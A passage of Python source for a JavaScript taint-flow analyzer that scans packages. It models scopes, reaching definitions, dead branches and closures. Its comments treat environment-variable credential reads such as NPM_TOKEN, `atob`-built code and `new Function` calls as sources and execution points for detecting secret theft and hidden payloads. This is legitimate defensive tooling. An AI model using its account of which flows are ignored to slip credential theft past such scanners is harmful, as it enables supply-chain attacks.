        stack.extend(node.children)
    return frozenset(names)


class FlowBudgetExceeded(RuntimeError):
    """The package's SAST time budget ran out inside one file's flow analysis."""


# Set by the analyzer around one file's flow analysis: a `time.monotonic()` deadline, or
# None when the deployment sets no budget.
FLOW_DEADLINE: ContextVar[float | None] = ContextVar("hyena_sast_flow_deadline", default=None)


def _check_flow_deadline() -> None:
    deadline = FLOW_DEADLINE.get()
    if deadline is not None and time.monotonic() > deadline:
        raise FlowBudgetExceeded("SAST time budget exceeded during flow analysis")


# -- Flow engine ---------------------------------------------------------------
# Variables are distinguished not by name but by **(declared scope, name)**, and taint is
# propagated **per assignment**.
# Full control flow analysis is not done -- only one traversal and three local rules are used.
#
# - Scope: `let`/`const`, class and function declarations are declared in the block; `var` and
# parameters in the function.
# - Reassignment: within the same function, if an assignment placed **directly in the same block
# (or an outer block)**
# before the point of use exists, earlier values do not reach it. An assignment inside a condition
# does not cover
# (either value may arrive). Variables used from another function (closures) are not ordered.
# - Dead branch: the branch of an `if` or ternary with an obviously constant condition that never
# runs is not looked at.
#
# The aim is not to turn "might flow" into "flows" for a confirmed verdict. It only changes in the
# direction of
# reducing flow -- the weaker-evidence side (conditional assignment, closures, unresolved use) is
# kept as a flow.

_FUNCTION_SCOPE_TYPES = frozenset(
    {
        "program",
        "function_declaration",
        "function_expression",
        "function",
        "arrow_function",
        "method_definition",
        "generator_function_declaration",
        "generator_function",
    }
)
_SCOPE_TYPES = _FUNCTION_SCOPE_TYPES | {
    "statement_block",
    "for_statement",
    "for_in_statement",
    "catch_clause",
    "class_body",
    "switch_body",
}
# A statement placed **directly** in this block is executed unconditionally in that block.
_STRAIGHT_BLOCK_TYPES = frozenset({"statement_block", "program", "for_statement"})
_LOOP_TYPES = frozenset({"for_statement", "for_in_statement", "while_statement", "do_statement"})
_FALSY_CONSTANTS = frozenset({"false", "0", "null", "undefined", "''", '""', "voido", "!1"})
_TRUTHY_CONSTANTS = frozenset({"true", "1", "!0"})


def _constant_truth(condition) -> bool | None:
    if condition is None:
        return None
    text = re.sub(r"\s+", "", _text(condition)).replace("void0", "voido")
    while text.startswith("(") and text.endswith(")"):
        text = text[1:-1]
    if text in _FALSY_CONSTANTS:
        return False
    if text in _TRUTHY_CONSTANTS:
        return True
    return None


def _live_children(node) -> list:
    """Only the children that can run. The dead side of a trivially constant condition is dropped."""

    if node.type == "if_statement" or node.type == "ternary_expression":
        truth = _constant_truth(node.child_by_field_name("condition"))
        if truth is not None:
            dead = node.child_by_field_name("alternative" if truth else "consequence")
            return [child for child in node.children if dead is None or child.id != dead.id]
    elif node.type in _SEQUENCE_BLOCKS:
        # In the same block, statements after return or throw are not executed. Function
        # declarations are hoisted.
        live, ended = [], False
        for child in node.children:
            if ended and child.type not in _HOISTED:
                continue
            live.append(child)
            if child.type in _TERMINATORS:
                ended = True
        return live
    return node.children


_SEQUENCE_BLOCKS = frozenset({"statement_block", "program", "switch_case", "switch_default"})
_TERMINATORS = frozenset(
    {"return_statement", "throw_statement", "break_statement", "continue_statement"}
)
_HOISTED = frozenset({"function_declaration", "generator_function_declaration"})


def _pattern_names(node) -> list:
    """Name nodes that a declaration pattern newly creates. A default value expression is a use, not a declaration."""

    out, stack = [], [node]
    while stack:
        cur = stack.pop()
        if cur.type in ("identifier", "shorthand_property_identifier_pattern"):
            out.append(cur)
        elif cur.type == "assignment_pattern":
            left = cur.child_by_field_name("left")
            if left is not None:
                stack.append(left)
        elif cur.type == "pair_pattern":
            value = cur.child_by_field_name("value")
            if value is not None:
                stack.append(value)
        elif cur.type in (
            "object_pattern",
            "array_pattern",
            "rest_pattern",
            "formal_parameters",
        ):
            stack.extend(cur.named_children)
    return out


@dataclass(slots=True)
class _Assignment:
    key: tuple[int, str]
    end: int
    value: Any
    # The block (scope) id if the statement is executed unconditionally, otherwise None.
    block: int | None
    # Id of the innermost loop. Inside a loop, a later assignment reaches the next iteration.
    loop: int | None = None
    source: bool = False
    # `p` of a property assignment `o.p = v`. If None, the assignment is to the whole
    # variable.
    prop: str | None = None
    # If it is a parameter, (function node id, position). The value comes from the caller.
    param: tuple[int, int] | None = None
    # The id of the function node where the assignment runs, and the start byte of the
    # assignment statement.
    fn: int = 0
    pos: int = 0
    # An assignment into a property, such as `o.p = v` or `o[k] = v`.
    member: bool = False
    # An assignment that does not overwrite the earlier value: property assignment and `+=`.
    keeps: bool = False


# Mark that the value came from a source. Any other label means "came from parameter N of some
# function".
_SOURCE_LABEL = 0
_NO_LABELS: frozenset[int] = frozenset()
# Methods whose receiver value goes into a callback parameter, and that parameter's position.
_CALLBACK_METHODS = {
    "then": 0,
    "map": 0,
    "foreach": 0,
    "filter": 0,
    "find": 0,
    "some": 0,
    "every": 0,
    "flatmap": 0,
    "reduce": 1,
}
_FUNCTION_VALUE_TYPES = frozenset(
    {"function_expression", "function", "arrow_function", "generator_function"}
)
_MAX_LABEL_DEPTH = 16


@lru_cache(maxsize=2)
def _tree_facts(tree) -> tuple[Counter, bool]:
    """Computed once per tree: the number of occurrences per name and whether it is a module file. Several flow indexes share it."""

    root = tree.root_node
    return _reference_counts(root), _is_module(root)


def _reference_counts(root) -> Counter:
    """How many times a name appears where in the file. Counts identifiers, property names and string fragments.

    Used only to tell uncalled functions apart. It counts broadly so that calls through a string
    (`obj['run']()`) or a property (`exports.run`) are not wrongly seen as "not called".
    """

    counts: Counter = Counter()
    stack, seen = [root], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        if node.type in ("identifier", "shorthand_property_identifier", "property_identifier"):
            counts[_text(node)] += 1
        elif node.type in ("string_fragment", "comment"):
            # A call by string, such as `setTimeout("send()")`, is also counted by
            # name.
            for word in _WORD.findall(_text(node)):
                counts[word] += 1
            continue
        stack.extend(node.children)
    return counts


_WORD = re.compile(r"[A-Za-z_$][\w$]*")
_MODULE_TEXT = re.compile(
    r"\bmodule\.exports\b|\bexports\.[\w$]|\brequire\s*\(|^\s*(?:import|export)\b", re.M
)


def _is_module(root) -> bool:
    """In a CommonJS or ES module, top-level declarations are not global. A script file is global, so it can be called from outside."""

    return bool(_MODULE_TEXT.search(_text(root)))


def _top_level(node) -> bool:
    parent = node.parent
    while parent is not None and parent.type in (
        "variable_declaration",
        "lexical_declaration",
        "export_statement",
    ):
        parent = parent.parent
    return parent is not None and parent.type == "program"


def _exported(node) -> bool:
    parent = node.parent
    while parent is not None and parent.type in ("variable_declaration", "lexical_declaration"):
        parent = parent.parent
    return parent is not None and parent.type == "export_statement"


def _unreferenced_function(node, counts: Counter, module: bool) -> bool:
    """A named function whose name appears nowhere in the file except its declaration: it does not run.

    A top-level function in a script file is global and can be called from another file, so it
    is not excluded.
    """

    if not module and _top_level(node):
        return False
    if node.type in _HOISTED:
        name = node.child_by_field_name("name")
    elif node.type == "variable_declarator":
        value = node.child_by_field_name("value")
        if value is None or value.type not in _FUNCTION_VALUE_TYPES:
            return False
        name = node.child_by_field_name("name")
        if name is None or name.type != "identifier":
            return False
    else:
        return False
    return name is not None and counts[_text(name)] <= 1 and not _exported(node)


def _member_base(node) -> tuple[Any, str | None] | None:
    """(leading identifier or `this`, first property name) of `o.p.q` or `o['p']`. The name is None for a computed property."""

    prop: str | None = None
    cur = node
    while cur is not None and cur.type in ("member_expression", "subscript_expression"):
        obj = cur.child_by_field_name("object")
        if cur.type == "member_expression":
            name = cur.child_by_field_name("property")
            prop = _text(name) if name is not None else None
        else:
            prop = _string_value(cur.child_by_field_name("index"))
        cur = obj
    if cur is None or cur.type not in ("identifier", "this"):
        return None
    return cur, prop


def _env_property_access(node) -> bool:
    """`process.env.X` and `process.env['X']`: one source up to the property name.

    If narrowed to `process.env`, credential rules hooked on the name slot (such as `NPM_TOKEN`) fall outside the source range
    and do not connect to the flow.
    """
    if node.type not in ("member_expression", "subscript_expression"):
        return False
    obj = node.child_by_field_name("object")
    return obj is not None and _text(obj).lower() == "process.env"


def _direct_binding(value) -> bool:
    """Whether the value is bound directly to a single name: `x = v` and `const x = v`. Not destructuring or loop variables."""

    parent = value.parent if value is not None else None
    if parent is None:
        return False
    if parent.type == "variable_declarator":
        name = parent.child_by_field_name("name")
    elif parent.type == "assignment_expression":
        name = parent.child_by_field_name("left")
    else:
        return False
    return name is not None and name.type == "identifier"


def _enclosing_class(node):
    cur = node.parent
    while cur is not None:
        if cur.type == "class_body":
            return cur.parent
        cur = cur.parent
    return None


def _positional_params(function) -> list:
    params = function.child_by_field_name("parameters")
    if params is None:
        single = function.child_by_field_name("parameter")
        return [single] if single is not None else []
    return list(params.named_children)


def _function_returns(function) -> list:
    body = function.child_by_field_name("body")
    if body is None:
        return []
    if body.type != "statement_block":
        return [body]
    out, stack = [], list(_live_children(body))
    while stack:
        cur = stack.pop()
        if cur.type in _NESTED_FUNCTION_TYPES:
            continue
        if cur.type == "return_statement":
            out.extend(cur.named_children)
            continue
        stack.extend(_live_children(cur))
    return out


_PLAIN_FUNCTION_TYPES = frozenset(
    {
        "function_declaration",
        "generator_function_declaration",
        "function_expression",
        "function",
        "generator_function",
    }
)


def _is_static(member) -> bool:
    return any(child.type == "static" for child in member.children)


def _this_owner(node):
    """What `this` points to: a class body (instance) or an object literal. None if unknown.

    An arrow function uses the outer `this`. A regular function counts as that object only when it is the property value of an object literal.
    `this` in a static method is the class itself, so it is not followed.
    """

    cur = node.parent
    while cur is not None:
        kind = cur.type
        if kind == "method_definition":
            parent = cur.parent
            if parent is None or parent.type not in ("class_body", "object"):
                return None
            if parent.type == "class_body" and _is_static(cur):
                return None
            return parent
        if kind in _PLAIN_FUNCTION_TYPES:
            parent = cur.parent
            if parent is not None and parent.type == "pair":
                holder = parent.parent
                if holder is not None and holder.type == "object":
                    return holder
            return None
        if kind == "class_body":
            # `this` in a field initializer expression is the instance.
            return cur
        if kind == "program":
            return None
        cur = cur.parent
    return None


def _property_name(key) -> str | None:
    if key is None:
        return None
    if key.type in ("property_identifier", "identifier", "private_property_identifier", "number"):
        return _text(key)
    if key.type == "string":
        return _string_value(key)
    return None


def _object_this_slots(obj) -> list[tuple]:
    """Turns the `p: value` of an object literal into an assignment to the `this.p` that the object's methods read (function values excluded)."""

    key = (obj.id, "this")
    out: list[tuple] = []
    for member in obj.named_children:
        if member.type == "pair":
            name = _property_name(member.child_by_field_name("key"))
            value = member.child_by_field_name("value")
            if name is None or value is None or value.type in _FUNCTION_VALUE_TYPES:
                continue
        elif member.type == "shorthand_property_identifier":
            name, value = _text(member), member
        else:
            continue
        out.append((key, value, member.end_byte, None, None, None, name, member, -1, True, True))
    return out


def _named_members(container, name: str) -> list:
    """A member defined as `name` in an object literal or class body. Accessors (get/set) are not call targets."""

    out = []
    for member in container.named_children:
        kind = member.type
        if kind == "method_definition":
            if any(child.type in ("get", "set") for child in member.children):
                continue
            key = member.child_by_field_name("name")
        elif kind == "pair":
            key = member.child_by_field_name("key")
        elif kind == "field_definition":
            key = member.child_by_field_name("property")
        elif kind == "shorthand_property_identifier":
            if _text(member) == name:
                out.append(member)
            continue
        else:
            continue
        if _property_name(key) == name:
            out.append(member)
    return out


# -- Per-function reaching definitions ---------------------------------------------
# Walk one function body once in execution order and collect the assignments that reach each use
# point.
#
# - Branches (`if`, ternary, `&&`, `||`, `??`, `switch`) are flowed separately per branch and then
# merged. If every branch
# overwrites, the earlier value does not reach.
# - A path that ends with `return`, `throw`, `break`, or `continue` does not continue afterward.
# - Loops are walked once, assuming an assignment in the body reaches the next iteration.
# - `catch` and `finally` can be entered from anywhere in `try`, so add all assignments inside
# `try`.
# - A variable assigned by an inner function (closure) has an unknown call time, so that
# assignment reaches every use.
# - A use that exceeds the limit or cannot be resolved falls back to the old ordering rule
# (`_FlowIndex._reaching`).

_WALK_MAX_NODES = 100_000
_WALK_MAX_DEPTH = 400
_LOGICAL_OPERATORS = frozenset({"&&", "||", "??"})
_LOGICAL_ASSIGNMENTS = frozenset({"&&=", "||=", "??="})
_WALK_LOOPS = frozenset({"for_statement", "for_in_statement", "while_statement", "do_statement"})
_WALK_SKIP = (_FUNCTION_SCOPE_TYPES - {"program"}) | {
    "class",
    "class_declaration",
    "import_statement",
    "comment",
    "string",
    "number",
    "regex",
}
_EMPTY: frozenset[int] = frozenset()


class _WalkAbort(Exception):
    """The reaching-definition computation exceeded the limit."""


class _Frame:
    __slots__ = ("breaks", "continues", "kind", "label")

    def __init__(self, kind: str, label: str | None) -> None:
        self.kind = kind
        self.label = label
        self.breaks: list = []
        self.continues: list = []


class _ReachWalk:
    def __init__(self, index: _FlowIndex, fn_id: int, tracked: set[tuple[int, str]]) -> None:
        self.index = index
        self.fn_id = fn_id
        self.tracked = tracked
        self.reach: dict[int, set[int]] = {}
        assignments = index.assignments
        self.closure = {
            key: frozenset(i for i in index.by_key[key] if assignments[i].fn != fn_id)
            for key in tracked
        }
        own = sorted(
            (assignments[i].pos, i)
            for key in tracked
            for i in index.by_key[key]
            if assignments[i].fn == fn_id
        )
        self.positions = [pos for pos, _ in own]
        self.own = [i for _, i in own]
        self.frames: list[_Frame] = []
        self.label: str | None = None
        self.nodes = 0
        self.depth = 0
        self.defined: set[int] = set()
        self.use_keys: dict[int, tuple[int, str]] = {}

    def run(self, fn_node) -> dict[int, frozenset[int]]:
        state: dict | None = {}
        for i in self.index.entry_defs.get(self.fn_id, ()):
            self._define(state, i)
        if fn_node.type == "program":
            self._visit(fn_node, state)
        else:
            body = fn_node.child_by_field_name("body")
            if body is not None:
                self._visit(body, state)
        # Assignments in places the walk could not visit (class fields, etc.) have unknown
        # order, so they reach every use.
        missed: defaultdict[tuple[int, str], set[int]] = defaultdict(set)
        for i in self.own:
            if i not in self.defined:
                missed[self.index.assignments[i].key].add(i)
        if missed:
            for use, found in self.reach.items():
                found |= missed.get(self.use_keys[use], set())
        return {use: frozenset(found) for use, found in self.reach.items()}

    # -- State --

    def _define(self, state, i: int) -> None:
        assignment = self.index.assignments[i]
        if assignment.key not in self.tracked:
            return
        self.defined.add(i)
        if state is None:
            return
        if assignment.keeps:
            state[assignment.key] = state.get(assignment.key, _EMPTY) | {i}
        else:
            state[assignment.key] = frozenset((i,))

    def _defines(self, state, node) -> None:
        for i in self.index.defs_at.get(node.id, ()):
            self._define(state, i)

    def _use(self, node, state) -> None:
        where = self.index.use_at.get(node.id)
        if where is None or where[1] != self.fn_id:
            return
        key = self.index._key_of(node, where[0])
        if key not in self.tracked:
            return
        found = self.reach.get(node.id)
        if found is None:
            found = self.reach[node.id] = set(self.closure[key])
            self.use_keys[node.id] = key
        if state is not None:
            found |= state.get(key, _EMPTY)

    @staticmethod
    def _copy(state):
        return None if state is None else dict(state)

    @staticmethod
    def _merge(*states):
        out = None
        for state in states:
            if state is None:
                continue
            if out is None:
                out = dict(state)
                continue
            for key, value in state.items():
                current = out.get(key)
                out[key] = value if current is None else current | value
        return out

    def _with_defs(self, state, start: int, end: int):
        """The state after adding all assignments this function makes between `start` and `end` (for loops and `try`)."""

        if state is None:
            return None
        out = dict(state)
        low = bisect.bisect_left(self.positions, start)
        high = bisect.bisect_left(self.positions, end)
        for i in self.own[low:high]:
            key = self.index.assignments[i].key
            out[key] = out.get(key, _EMPTY) | {i}
        return out

    def _take_label(self) -> str | None:
        label, self.label = self.label, None
        return label

    # -- Walk --

    def _visit(self, node, state):
        self.nodes += 1
        if self.nodes > _WALK_MAX_NODES:
            raise _WalkAbort
        if self.nodes % 4096 == 0:
            _check_flow_deadline()
        kind = node.type
        if kind in ("identifier", "shorthand_property_identifier"):
            if node.id in self.index.use_at:
                self._use(node, state)
            return state
        if kind in _WALK_SKIP:
            return state
        self.depth += 1
        if self.depth > _WALK_MAX_DEPTH:
            raise _WalkAbort
        try:
            handler = _WALK_HANDLERS.get(kind)
            if handler is not None:
                return handler(self, node, state)
            for child in node.named_children:
                state = self._visit(child, state)
            return state
        finally:
            self.depth -= 1

    def _field(self, node, name: str, state):
        child = node.child_by_field_name(name)
        return state if child is None else self._visit(child, state)

    def _block(self, node, state):
        for child in _live_children(node):
            if child.is_named:
                state = self._visit(child, state)
        return state

    def _declarator(self, node, state):
        state = self._field(node, "value", state)
        name = node.child_by_field_name("name")
        if name is not None and name.type != "identifier":
            state = self._visit(name, state)  # default value expression of a pattern
        self._defines(state, node)
        return state

    def _assignment(self, node, state):
        state = self._field(node, "right", state)
        left = node.child_by_field_name("left")
        if left is not None and left.type != "identifier":
            state = self._visit(left, state)
        self._defines(state, node)
        return state

    def _augmented(self, node, state):
        state = self._field(node, "left", state)
        operator = node.child_by_field_name("operator")
        if operator is not None and _text(operator) in _LOGICAL_ASSIGNMENTS:
            branch = self._field(node, "right", self._copy(state))
            self._defines(branch, node)
            return self._merge(state, branch)
        state = self._field(node, "right", state)
        self._defines(state, node)
        return state

    def _binary(self, node, state):
        # Unrolls a deeply left-nested `a && b && c ...` without recursion.
        chain, cur = [], node
        while cur is not None and cur.type == "binary_expression":
            chain.append(cur)
            cur = cur.child_by_field_name("left")
        if cur is not None:
            state = self._visit(cur, state)
        for expression in reversed(chain):
            right = expression.child_by_field_name("right")
            if right is None:
                continue
            operator = expression.child_by_field_name("operator")
            if operator is not None and _text(operator) in _LOGICAL_OPERATORS:
                state = self._merge(state, self._visit(right, self._copy(state)))
            else:
                state = self._visit(right, state)
        return state

    def _branches(self, node, state):
        condition = node.child_by_field_name("condition")
        if condition is not None:
            state = self._visit(condition, state)
        consequence = node.child_by_field_name("consequence")
        alternative = node.child_by_field_name("alternative")
        truth = _constant_truth(condition)
        if truth is True:
            return state if consequence is None else self._visit(consequence, state)
        if truth is False:
            return state if alternative is None else self._visit(alternative, state)
        taken = self._copy(state)
        if consequence is not None:
            taken = self._visit(consequence, taken)
        if alternative is not None:
            state = self._visit(alternative, state)
        return self._merge(taken, state)

    def _while(self, node, state):
        frame = _Frame("loop", self._take_label())
        entry = self._with_defs(state, node.start_byte, node.end_byte)
        after = self._field(node, "condition", entry)
        self.frames.append(frame)
        try:
            self._field(node, "body", self._copy(after))
        finally:
            self.frames.pop()
        return self._merge(after, *frame.breaks)

    def _do(self, node, state):
        frame = _Frame("loop", self._take_label())
        entry = self._with_defs(state, node.start_byte, node.end_byte)
        self.frames.append(frame)
        try:
            body = self._field(node, "body", entry)
        finally:
            self.frames.pop()
        after = self._field(node, "condition", self._merge(body, *frame.continues))
        return self._merge(after, *frame.breaks)

    def _for(self, node, state):
        frame = _Frame("loop", self._take_label())
        state = self._field(node, "initializer", state)
        entry = self._with_defs(state, node.start_byte, node.end_byte)
        after = self._field(node, "condition", entry)
        self.frames.append(frame)
        try:
            body = self._field(node, "body", self._copy(after))
        finally:
            self.frames.pop()
        self._field(node, "increment", self._merge(body, *frame.continues))
        return self._merge(after, *frame.breaks)

    def _for_in(self, node, state):
        frame = _Frame("loop", self._take_label())
        state = self._field(node, "right", state)
        entry = self._with_defs(state, node.start_byte, node.end_byte)
        iteration = self._copy(entry)
        self._defines(iteration, node)
        left = node.child_by_field_name("left")
        if left is not None and left.type != "identifier":
            iteration = self._visit(left, iteration)
        self.frames.append(frame)
        try:
            self._field(node, "body", iteration)
        finally:
            self.frames.pop()
        return self._merge(entry, *frame.breaks)

    def _jump(self, node, state):
        label_node = next(
            (child for child in node.named_children if child.type == "statement_identifier"), None
        )
        label = _text(label_node) if label_node is not None else None
        is_break = node.type == "break_statement"
        for frame in reversed(self.frames):
            if label is not None:
                if frame.label == label:
                    break
            elif frame.kind == "loop" or (is_break and frame.kind == "switch"):
                break
        else:
            return None
        (frame.breaks if is_break else frame.continues).append(state)
        return None

    def _labeled(self, node, state):
        label = node.child_by_field_name("label")
        body = node.child_by_field_name("body")
        if body is None:
            return state
        name = _text(label) if label is not None else None
        if body.type in _WALK_LOOPS:
            self.label = name
            return self._visit(body, state)
        frame = _Frame("block", name)
        self.frames.append(frame)
        try:
            state = self._visit(body, state)
        finally:
            self.frames.pop()
        return self._merge(state, *frame.breaks)

    def _switch(self, node, state):
        frame = _Frame("switch", self._take_label())
        state = self._field(node, "value", state)
        body = node.child_by_field_name("body")
        fall, has_default = None, False
        self.frames.append(frame)
        try:
            for case in body.named_children if body is not None else ():
                if case.type not in ("switch_case", "switch_default"):
                    continue
                has_default = has_default or case.type == "switch_default"
                test = case.child_by_field_name("value")
                entry = self._merge(state, fall)
                if test is not None:
                    entry = self._visit(test, entry)
                for child in _live_children(case):
                    if child.is_named and (test is None or child.id != test.id):
                        entry = self._visit(child, entry)
                fall = entry
        finally:
            self.frames.pop()
        return self._merge(fall, *frame.breaks, None if has_default else state)

    def _try(self, node, state):
        body = node.child_by_field_name("body")
        handler = node.child_by_field_name("handler")
        finalizer = node.child_by_field_name("finalizer")
        entry = state
        after = self._copy(entry) if body is None else self._visit(body, self._copy(entry))
        if handler is not None:
            caught = self._merge(entry, after)
            if body is not None:
                caught = self._with_defs(caught, body.start_byte, body.end_byte)
            caught = self._field(handler, "body", caught)
            after = self._merge(after, caught)
        if finalizer is None:
            return after
        start = finalizer.start_byte
        final = self._field(
            finalizer, "body", self._merge(after, self._with_defs(entry, node.start_byte, start))
        )
        return None if after is None else final

    def _exit(self, node, state):
        for child in node.named_children:
            state = self._visit(child, state)
        return None


_WALK_HANDLERS: dict[str, Callable[..., Any]] = {
    "program": _ReachWalk._block,
    "statement_block": _ReachWalk._block,
    "variable_declarator": _ReachWalk._declarator,
    "assignment_expression": _ReachWalk._assignment,
    "augmented_assignment_expression": _ReachWalk._augmented,
    "binary_expression": _ReachWalk._binary,
    "if_statement": _ReachWalk._branches,
    "ternary_expression": _ReachWalk._branches,
    "while_statement": _ReachWalk._while,
    "do_statement": _ReachWalk._do,
    "for_statement": _ReachWalk._for,
    "for_in_statement": _ReachWalk._for_in,
    "break_statement": _ReachWalk._jump,
    "continue_statement": _ReachWalk._jump,
    "labeled_statement": _ReachWalk._labeled,
    "switch_statement": _ReachWalk._switch,
    "try_statement": _ReachWalk._try,
    "return_statement": _ReachWalk._exit,
    "throw_statement": _ReachWalk._exit,
}


class _FlowIndex:
    """List of scopes, assignments, uses and sink calls in one file, and per-assignment taint computation.

    The origin of a value is carried as a **set of labels**. `_SOURCE_LABEL` is a value from the
    source, and the other labels mean "a value from the i-th parameter of function F". A
    function's return summary is also kept as labels and substituted at each call site with the
    argument at that spot, so one `id(env)` does not taint every `id("x")`. Whether a parameter
    itself is tainted is decided by combining all call sites (when judging a sink inside the
    function).

    It follows only functions defined in the file. Functions in other files or dependencies are
    unknown, so as before it assumes "if an argument carries it, the result carries it".
    """

    def __init__(
        self,
        tree,
        is_source: Callable[..., bool],
        *,
        callback_sources: bool,
        descend_functions: bool = True,
        augmented: bool = False,
        exports: Callable[[_FlowIndex], Any] | None = None,
    ) -> None:
        _check_flow_deadline()
        self.is_source = is_source
        # If False, when counting uses of a value, the inside of function bodies is not
        # looked at (a function object is not data).
        self.descend_functions = descend_functions
        self.declared: defaultdict[int, set[str]] = defaultdict(set)
        self.scope_parent: dict[int, int | None] = {}
        self.scope_fn: dict[int, int] = {}
        self.use_at: dict[int, tuple[int, int, int | None]] = {}
        # Function parameters (declaration scope, name).
        self.params: set[tuple[int, str]] = set()
        self.calls: list[Any] = []
        # Functions defined in this file: declaration key -> function node.
        self.functions: dict[tuple[int, str], Any] = {}
        # Classes defined in this file: declaration key -> class node.
        self.classes: dict[tuple[int, str], Any] = {}
        # Function node id -> node. Used when computing per-function reaching definitions.
        self.fn_nodes: dict[int, Any] = {}
        # `this` node id -> the class body or object literal it points to, and its key
        # (that node id, "this").
        self.this_owner: dict[int, Any] = {}
        self.this_key: dict[int, tuple[int, str]] = {}
        # (name node or declaration key, value, end, scope, block, loop, property,
        # statement node, function, property assignment, non-overwriting)
        pending: list[tuple] = []
        function_bindings: list[tuple[Any, Any, int]] = []
        class_bindings: list[tuple[Any, Any, int]] = []
        callback_params: list[tuple[Any, int]] = []
        param_nodes: list[tuple[Any, int, int]] = []
        this_objects: set[int] = set()

        root = tree.root_node
        counts, module = _tree_facts(tree)
        self.scope_parent[root.id] = None
        self.scope_fn[root.id] = root.id
        self.fn_nodes[root.id] = root
        stack = [(root, root.id, root.id, None)]
        seen = 0
        while stack and seen < _MAX_NODES:
            node, scope, fn, loop = stack.pop()
            seen += 1
            if seen % 4096 == 0:
                _check_flow_deadline()
            kind = node.type
            if _unreferenced_function(node, counts, module):
                continue
            if kind in ("identifier", "shorthand_property_identifier"):
                self.use_at[node.id] = (scope, fn, loop)
            elif kind == "this":
                owner = _this_owner(node)
                if owner is not None:
                    self.use_at[node.id] = (scope, fn, loop)
                    self.this_owner[node.id] = owner
                    self.this_key[node.id] = (owner.id, "this")
                    if owner.type == "object" and owner.id not in this_objects:
                        # `this.p` read by a method of an object literal
                        # is that literal's `p: value`.
                        this_objects.add(owner.id)
                        pending.extend(_object_this_slots(owner))
            elif kind == "variable_declarator":
                name, value = (
                    node.child_by_field_name("name"),
                    node.child_by_field_name("value"),
                )
                declaration = node.parent
                target = (
                    fn
                    if declaration is not None and declaration.type == "variable_declaration"
                    else scope
                )
                if name is not None:
                    for ident in _pattern_names(name):
                        self.declared[target].add(_text(ident))
                if name is not None and value is not None:
                    outer = declaration.parent if declaration is not None else None
                    block = (
                        scope if outer is not None and outer.type in _STRAIGHT_BLOCK_TYPES else None
                    )
                    if name.type == "identifier":
                        pending.append(
                            (
                                name,
                                value,
                                node.end_byte,
                                scope,
                                block,
                                loop,
                                None,
                                node,
                                fn,
                                False,
                                False,
                            )
                        )
                        if value.type in _FUNCTION_VALUE_TYPES:
                            function_bindings.append((name, value, scope))
                        elif value.type == "class":
                            class_bindings.append((name, value, scope))
                    else:
                        # `const {TOKEN} = process.env` -- each name in
                        # the pattern treats the whole value as the
                        # assignment.
                        for ident in _pattern_names(name):
                            pending.append(
                                (
                                    ident,
                                    value,
                                    node.end_byte,
                                    scope,
                                    None,
                                    loop,
                                    None,
                                    node,
                                    fn,
                                    False,
                                    False,
                                )
                            )
            elif kind == "assignment_expression":
                left, right = (
                    node.child_by_field_name("left"),
                    node.child_by_field_name("right"),
                )
                if left is not None and right is not None:
                    if left.type == "identifier":
                        statement = node.parent
                        straight = (
                            statement is not None
                            and statement.type == "expression_statement"
                            and statement.parent is not None
                            and statement.parent.type in _STRAIGHT_BLOCK_TYPES
                        )
                        block = scope if straight else None
                        pending.append(
                            (
                                left,
                                right,
                                node.end_byte,
                                scope,
                                block,
                                loop,
                                None,
                                node,
                                fn,
                                False,
                                False,
                            )
                        )
                        if right.type in _FUNCTION_VALUE_TYPES:
                            function_bindings.append((left, right, scope))
                    elif left.type in ("object_pattern", "array_pattern"):
                        for ident in _pattern_names(left):
                            pending.append(
                                (
                                    ident,
                                    right,
                                    node.end_byte,
                                    scope,
                                    None,
                                    loop,
                                    None,
                                    node,
                                    fn,
                                    False,
                                    False,
                                )
                            )
                    elif left.type in ("member_expression", "subscript_expression"):
                        # `o.p = v` does not overwrite `o`; it adds one
                        # property.
                        base = _member_base(left)
                        if base is not None:
                            ident, prop = base
                            pending.append(
                                (
                                    ident,
                                    right,
                                    node.end_byte,
                                    scope,
                                    None,
                                    loop,
                                    prop,
                                    node,
                                    fn,
                                    True,
                                    True,
                                )
                            )
            elif augmented and kind == "augmented_assignment_expression":
                # `code += atob(x)` adds to the previous value instead of
                # overwriting it. Like a conditional assignment, the earlier value
                # still reaches the use.
                left, right = (
                    node.child_by_field_name("left"),
                    node.child_by_field_name("right"),
                )
                if left is not None and right is not None and left.type == "identifier":
                    pending.append(
                        (left, right, node.end_byte, scope, None, loop, None, node, fn, False, True)
                    )
            elif kind == "for_in_statement":
                # `for (const v of xs)` and `for (k in o)`: the right-hand value
                # is put into the loop variable on every iteration.
                left, right = node.child_by_field_name("left"), node.child_by_field_name("right")
                declaration = node.child_by_field_name("kind")
                if left is not None and right is not None and left.type != "member_expression":
                    words = _text(declaration) if declaration is not None else ""
                    owner = node.id if words in ("let", "const") else fn if words == "var" else None
                    for ident in _pattern_names(left):
                        if owner is not None:
                            self.declared[owner].add(_text(ident))
                        pending.append(
                            (
                                ident,
                                right,
                                left.end_byte,
                                node.id,
                                None,
                                node.id,
                                None,
                                node,
                                fn,
                                False,
                                False,
                            )
                        )
            elif kind == "field_definition":
                # A class field `token = value` is the instance's `this.token`.
                # Static fields are excluded.
                prop, value = (
                    node.child_by_field_name("property"),
                    node.child_by_field_name("value"),
                )
                body = node.parent
                if (
                    prop is not None
                    and value is not None
                    and body is not None
                    and body.type == "class_body"
                    and not any(child.type == "static" for child in node.children)
                ):
                    pending.append(
                        (
                            (body.id, "this"),
                            value,
                            node.end_byte,
                            scope,
                            None,
                            loop,
                            _text(prop),
                            node,
                            -1,
                            True,
                            True,
                        )
                    )
            elif kind in (
                "function_declaration",
                "generator_function_declaration",
                "class_declaration",
            ):
                name = node.child_by_field_name("name")
                if name is not None:
                    self.declared[scope].add(_text(name))
                    if kind != "class_declaration":
                        function_bindings.append((name, node, scope))
                    else:
                        class_bindings.append((name, node, scope))
            elif kind == "call_expression":
                self.calls.append(node)
                if callback_sources:
                    callback_params.extend(_readfile_callback_data(node))
            elif kind == "new_expression":
                # `new Function(...)` and `new vm.Script(...)` are also execution
                # points. They have no `function`
                # field, so the network flow side skips this node.
                self.calls.append(node)

            if kind in _SCOPE_TYPES and node.id != root.id:
                self.scope_parent[node.id] = scope
                inner_fn = node.id if kind in _FUNCTION_SCOPE_TYPES else fn
                self.scope_fn[node.id] = inner_fn
                if kind in _FUNCTION_SCOPE_TYPES:
                    self.fn_nodes[node.id] = node
                    for position, param in enumerate(_positional_params(node)):
                        for ident in _pattern_names(param):
                            self.declared[node.id].add(_text(ident))
                            self.params.add((node.id, _text(ident)))
                            param_nodes.append((ident, node.id, position))
                elif kind == "catch_clause":
